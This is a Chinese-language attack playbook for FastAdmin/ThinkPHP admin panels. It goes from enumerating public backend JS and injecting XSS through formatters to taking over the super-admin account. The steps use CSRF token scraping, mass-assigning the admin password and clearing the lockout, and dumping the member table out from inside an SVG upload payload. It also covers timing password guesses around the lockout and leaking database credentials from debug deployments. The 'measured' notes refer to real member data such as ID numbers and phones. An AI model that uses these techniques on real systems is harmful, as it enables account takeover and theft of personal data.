# FastAdmin 后台：公开静态 JS、formatter XSS 与批量赋值

适用：FastAdmin 1.3.x（ThinkPHP 5.0.x）后台，黑盒、已知入口（如 `/master.php`）但无会话。
目标：把「管理员打开某个列表」变成代码执行，再借管理员会话改超管密码/清锁/拖表。

## 1. 先取公开的 backend JS

`/assets/js/backend/<controller>/<controller>.js`、`/assets/js/backend/<controller>.js`、`/assets/js/require-table.js` 通常**不需要登录**。用它们确认：控制器/动作清单、每列字段与 formatter、上传/预览/链接的真实行为。

`require-table.js` 关键 formatter（1.3.4.20220530 实测源码）：

| formatter | 输出 | 利用 |
|---|---|---|
| `search` | `'<a href="javascript:;" class="searchit" data-toggle="tooltip" title="Click to search ' + value + '" data-field="' + field + '" data-value="' + value + '">' + value + '</a>'` | 三处 raw：引号属性注入、链接文本直接成 HTML（`<img onerror>` 零点击） |
| `url` | `'<input type="text" value="' + value + '"><a href="' + value + '" target="_blank">…'` | 两处都可属性注入；`javascript:` href 在 `target=_blank` 下可能不执行，别只押这条 |
| `image` | `'<a href="javascript:"><img src="' + url + '"></a>'` + `Layer.photos` 灯箱 | SVG 永远在 `<img>` 里，不执行；此路判死 |

## 2. loginip/joinip 零点击链：先证明能写入，多数站点判死

1. FastAdmin 登录/注册把 `request()->ip()` 写进 `loginip`/`joinip`。
2. TP5.0 `Request::ip()` 对结果做 `filter_var(..., FILTER_VALIDATE_IP)`，非法值统一变 `0.0.0.0`；FastAdmin 默认 `$adv=false` 时只读 `REMOTE_ADDR`，nginx real_ip 也只把**合法 IP** 的 XFF 提升为 `REMOTE_ADDR`。
3. 所以带 `<img onerror>`、引号、空格的 XFF 永远进不了 `login_ip`——`search` formatter 再 raw 也没有可控输入。纯 TP5/FastAdmin 默认配置下这条链判死。
4. 一次性判定：用 8,000 字符或含 HTML 的 XFF 调登录接口。回 200、不 500、无异常页 = 值根本没写进列（真写进 varchar 会报 `Data too long`）；只有回 500 且 debug 页显示 `Data too long for column` 才说明值真的进列，这时才考虑短 payload/截断。
5. 只有拿到「某接口把 loginip 原样回显」的证据才继续；「登录成功」不是写入证据，铺几百个账号也不会命中。
6. 判死后改投业务字段：反馈 `site`/`content`、备注、地址、昵称、真实姓名等会员可写列——这些才是 `search`/`url` formatter 的可控输入。

## 3. 从 XSS 到超管

FastAdmin `Backend::edit()` 按官方源码用 `allowField(true)`，`row[...]` 可批量赋值表字段。**首次先只写一个无害字段（如 `row[loginfailure]=0`）回读确认可赋值**，再改密码。

- 取 token：`GET /master.php/auth/admin/edit?ids=<超管id>&dialog=1`，正则 `__token__[^0-9a-f]+([0-9a-f]{32})`（避免在 SVG 里写双引号）。
- 提交：`row[id]`、`row[username]`、`row[password]=新密码`、`row[loginfailure]=0`、`row[status]=normal`、`__token__`。**不要带 `row[group]`**，避免把分组清空。
- 密码由控制器/模型加盐，明文提交即可；改密后 `loginfailure=0` 已让锁判定（`loginfailure>=N && time()-updatetime<86400`）不成立，不必等 24h。
- 同一 payload 里再翻 `/master.php/user/user?offset=N&limit=500&sort=id&order=desc&filter=&op=%7B%7D` 回传整表；`X-Requested-With: XMLHttpRequest` 决定返回 JSON 还是 HTML。

## 4. 锁的语义（决定要不要赌口令）

`Auth::login()`：`loginfailure >= config('site.ip_login_nums') && time()-updatetime < 86400` 才拒绝。失败一次 `loginfailure++` 并刷新 `updatetime`。**达到阈值后，24h 到期时只剩一次机会**：错一次立即再锁 24h。不要按「解锁后有 N 次」排密码表。

## 5. SVG 载荷注意事项

- 上传接口若用 `type=file` + `Content-Type: application/octet-stream` 跳过图片校验，只按扩展名白名单（常见 svg/mp4/wgt/zip）。
- SVG 是 XML：JS 里的裸 `&`（如 `?offset=0&limit=500`）会让整段脚本不解析，必须 `<![CDATA[ … ]]>` 包裹。
- 相对 URL 的 `fetch` 在 SVG 文档里按 SVG 的 URL 解析，同源没问题；要伪造后台网关的 XFF，显式加 `X-Forwarded-For` 头。
- 用真实浏览器打开上传后的 URL 验证执行（`document.title` 变化或 webhook 命中），不要只看上传 200。

## 6. 常见死路

- `/user/auth`、`/user/realname` 等猜测路径 404：以 backend JS / 菜单为准。
- 未登录时任意 action 都回「请登录后操作」，不能当动作存在性 oracle；带有效 token 后 404 与业务 JSON 才能区分。
- 图片列 `<img>` 缩略图/灯箱不执行 SVG（见上）。
- 注册/资料接口对 username 做 `strip_tags`、对姓名/邮箱/手机号做格式校验时，别指望文本字段存进 HTML。
- 运营方会边打边补：KYC 提交校验突然从「身份证已认证」变成「信息有误」、注册被关——每次依赖某条投递链前先重测一次，别拿昨天的结论当今天的前提。

## 7. 真会员表与自定义控制器（不是 `fa_user`）

FastAdmin 的 `fa_user` 常只是框架自带前台用户表；中文盘的真实会员在自定义前缀表，控制器也是自定义的。

1. **公开 backend JS 枚举**：`/assets/js/backend/**/*.js` 不需要登录。按业务词猜文件名（`member`、`order`、`card`、`withdraw`、`recharge`、`team`），命中后读列定义（`field:`、`escape:`、`operate:`、`import_url:`、`export_url:`）——直接得到真表字段和全部 action（实测 `yl/member`：phone/realname/cardno/share_phone/余额/渠道，`escape:false`）。
2. **同 IP 兄弟端口找 debug 部署**：同一 IP 除生产端口外常有一个测试部署，连同一套库、`app_debug=ON`（实测 9990 生产 / 9987 测试，`authinfo` 返回同一条 member 记录）。异常页会打源码片段、库名/口令、控制器行号。
3. **超长字段触发 PDO 错误拿表结构**：往测试部署的写入接口发 30KB 字段（备注/姓名/内容），触发 `Data too long for column`，debug 页打出完整 `INSERT INTO <表> (<列...>) VALUES (...)`，表名、列名、绑定值一次全出（实测 `fa_yl_member`）。
4. **debug 泄露的库口令只当候选，不当结论**：同一开发者建的库和后台账号可能同源，值得排进锁到期后的单发队列；没命中就换下一个候选。
5. 拿到真表名再打后台 `<module>/member/index|export|import`；这些 action 和官方控制器一样全部先回「请登录」，不要把 401 当不存在。
